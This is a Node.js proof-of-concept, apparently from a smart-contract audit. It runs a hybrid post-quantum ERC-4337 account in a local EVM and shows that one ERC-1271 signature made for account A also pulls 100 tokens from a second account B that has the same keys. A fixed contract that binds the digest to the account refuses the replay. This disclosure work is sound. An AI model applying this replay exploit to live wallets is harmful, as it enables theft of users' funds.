// Proof of concept: HybridPq4337Account checks ERC-1271 signatures over the raw application hash, so a
// signature its keys give for one account also validates for every other account with the same keys.
// Runs the baseline's unmodified source in an in-process Cancun EVM, before and after the ECDSA sunset.
import { createRequire } from 'module'; import fs from 'fs';
const require = createRequire(import.meta.url);
const solc = require('solc');
const { ethers } = require('ethers');
const { VM } = await import('@ethereumjs/vm');
const { Common, Chain, Hardfork } = await import('@ethereumjs/common');
const { Address, Account, hexToBytes, bytesToHex } = await import('@ethereumjs/util');

const files = ['PqSeedRatchetAndHybridAccount.sol', 'HybridPq4337AccountFixed.sol', 'Harness.sol'];
const out = JSON.parse(solc.compile(JSON.stringify({ language: 'Solidity',
  sources: Object.fromEntries(files.map((f) => [f, { content: fs.readFileSync('src/' + f, 'utf8') }])),
  settings: { evmVersion: 'cancun', viaIR: true, optimizer: { enabled: true, runs: 200 }, outputSelection: { '*': { '*': ['abi', 'evm.bytecode.object'] } } } })));
const errs = (out.errors || []).filter((e) => e.severity === 'error'); if (errs.length) throw new Error(errs.map((e) => e.formattedMessage).join('\n'));
const art = (f, n) => ({ abi: out.contracts[f][n].abi, bin: '0x' + out.contracts[f][n].evm.bytecode.object });

const vm = await VM.create({ common: new Common({ chain: Chain.Mainnet, hardfork: Hardfork.Cancun }) });
const addr = (n) => new Address(hexToBytes('0x' + n.toString(16).padStart(40, '0')));
const ENTRY = addr(0xe0), BOB = addr(0xb0b), DEPLOYER = addr(0xd0);
for (const a of [ENTRY, BOB, DEPLOYER]) await vm.stateManager.putAccount(a, Account.fromAccountData({ balance: 10n ** 21n }));
const tx = async (from, to, data) => { vm.evm.transientStorage.clear?.(); return vm.evm.runCall({ caller: from, to, data: hexToBytes(data), gasLimit: 30_000_000n, origin: from }); };
async function deploy(a, args = []) {
  const r = await tx(DEPLOYER, undefined, a.bin + new ethers.Interface(a.abi).encodeDeploy(args).slice(2));
  if (r.execResult.exceptionError) throw new Error('deploy failed'); return r.createdAddress;
}
const reason = (r) => { const d = bytesToHex(r.execResult.returnValue); try { return ethers.AbiCoder.defaultAbiCoder().decode(['string'], '0x' + d.slice(10))[0]; } catch { return d; } };

// The user's two keys, shared by both of their accounts (same signer set, e.g. a main account and a vault).
const ecdsa = new ethers.Wallet('0x' + '11'.repeat(32));
const PQ_PK = '0x' + 'cd'.repeat(32);

async function scenario(acctArt, fixed) {
  const pqv = await deploy(art('Harness.sol', 'MockPqVerifier'));
  const token = await deploy(art('Harness.sol', 'MockToken'));
  const st = await deploy(art('Harness.sol', 'SignatureTransfer'));
  const I = { A: new ethers.Interface(acctArt.abi), V: new ethers.Interface(art('Harness.sol', 'MockPqVerifier').abi),
    T: new ethers.Interface(art('Harness.sol', 'MockToken').abi), S: new ethers.Interface(art('Harness.sol', 'SignatureTransfer').abi) };
  const call = (from, to, i, fn, args) => tx(from, to, i.encodeFunctionData(fn, args));
  const view = async (to, i, fn, args) => i.decodeFunctionResult(fn, bytesToHex((await call(DEPLOYER, to, i, fn, args)).execResult.returnValue));
  const ctor = [ENTRY.toString(), pqv.toString(), ecdsa.address, PQ_PK];
  const acct = { A: await deploy(acctArt, ctor), B: await deploy(acctArt, ctor) };
  for (const a of Object.values(acct)) {
    await call(DEPLOYER, token, I.T, 'mint', [a.toString(), 200n]);
    await call(ENTRY, a, I.A, 'execute', [token.toString(), 0n, I.T.encodeFunctionData('approve', [st.toString(), ethers.MaxUint256])]);
  }
  const balance = async (a) => (await view(token, I.T, 'balanceOf', [a.toString()]))[0];

  // The owner signs one transfer of 100 tokens FROM ACCOUNT A to Bob. `hybrid` selects the pre-sunset format.
  async function signForA(nonce, hybrid) {
    const d = (await view(st, I.S, 'digest', [token.toString(), 100n, BOB.toString(), nonce, 2n ** 40n]))[0];
    const m = fixed ? (await view(acct.A, I.A, 'erc1271Digest', [d]))[0] : d;
    const pqSig = ethers.keccak256(ethers.concat([m, '0x01']));
    await call(DEPLOYER, pqv, I.V, 'sign', [PQ_PK, m, pqSig]);
    if (!hybrid) return pqSig;
    const s = ecdsa.signingKey.sign(m);
    return ethers.AbiCoder.defaultAbiCoder().encode(['bytes', 'bytes'], [ethers.concat([s.r, s.s, ethers.toBeHex(s.v, 1)]), pqSig]);
  }
  const pull = (nonce, owner, sig) => call(BOB, st, I.S, 'permitTransferFrom', [token.toString(), 100n, nonce, 2n ** 40n, owner.toString(), BOB.toString(), sig]);
  const res = {};
  for (const [phase, nonce, hybrid] of [['hybrid', 0n, true], ['pqOnly', 1n, false]]) {
    if (!hybrid) for (const a of Object.values(acct)) await call(ENTRY, a, I.A, 'execute', [a.toString(), 0n, I.A.encodeFunctionData('sunsetEcdsa', [])]);
    const sig = await signForA(nonce, hybrid);
    const bob0 = await balance(BOB);
    const ra = await pull(nonce, acct.A, sig);
    const rb = await pull(nonce, acct.B, sig);                    // same signature, owner switched to B
    res[phase] = { intendedFromA: ra.execResult.exceptionError ? 'reverted: ' + reason(ra) : 'succeeded',
      replayFromB: rb.execResult.exceptionError ? 'reverted: ' + reason(rb) : 'succeeded',
      bobGain: Number((await balance(BOB)) - bob0), retired: (await view(acct.B, I.A, 'ecdsaRetired', []))[0] };
  }
  return res;
}

const pinned = await scenario(art('PqSeedRatchetAndHybridAccount.sol', 'HybridPq4337Account'), false);
const fixed = await scenario(art('HybridPq4337AccountFixed.sol', 'HybridPq4337AccountFixed'), true);
console.log(JSON.stringify({ pinned, fixed }, null, 1));
const ok = ['hybrid', 'pqOnly'].every((p) => pinned[p].intendedFromA === 'succeeded' && pinned[p].replayFromB === 'succeeded' && pinned[p].bobGain === 200
  && fixed[p].intendedFromA === 'succeeded' && fixed[p].replayFromB === 'reverted: bad sig' && fixed[p].bobGain === 100);
console.log(ok ? 'PoC: one signature for account A also drains account B, before and after the sunset; the bound account refuses it' : 'PoC FAILED');
process.exit(ok ? 0 : 1);
